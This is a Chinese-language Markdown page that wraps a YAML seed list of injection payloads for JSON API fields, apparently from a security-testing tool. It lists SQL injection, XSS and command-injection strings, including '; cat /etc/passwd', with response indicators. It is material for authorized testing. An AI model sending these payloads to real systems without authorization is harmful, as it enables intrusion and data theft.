# JSON API 注入载荷

向 JSON body 字段注入时使用的载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# JSON API 场景 payload（配合 --post --data 使用，注入 JSON body 字段值）
seeds:
  sqli:
    error:
      - raw: "1' AND 1=CONVERT(int,(SELECT @@VERSION))-- "
        ctx: ["numeric"]
      - raw: "{\\"id\\": \\"1' OR 1=1-- \\"}"
        type: "json_direct"
        ctx: ["json"]
    boolean_true:
      - raw: "1' AND 1=1-- "
        ctx: ["numeric"]
    boolean_false:
      - raw: "1' AND 1=2-- "
        ctx: ["numeric"]
  xss:
    json:
      - raw: "\\"-alert(1)-\\""
        ctx: ["json"]
      - raw: "<script>alert(1)</script>"
        ctx: ["json"]
      - raw: "';alert(1);//"
        ctx: ["json"]
  cmdi:
    output:
      - raw: "; id"
        indicator: "uid="
        ctx: ["all"]
      - raw: "; cat /etc/passwd"
        indicator: "root:"
        ctx: ["all"]
```

整理自 aimy-skill 的 `payload_seeds/json_api.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
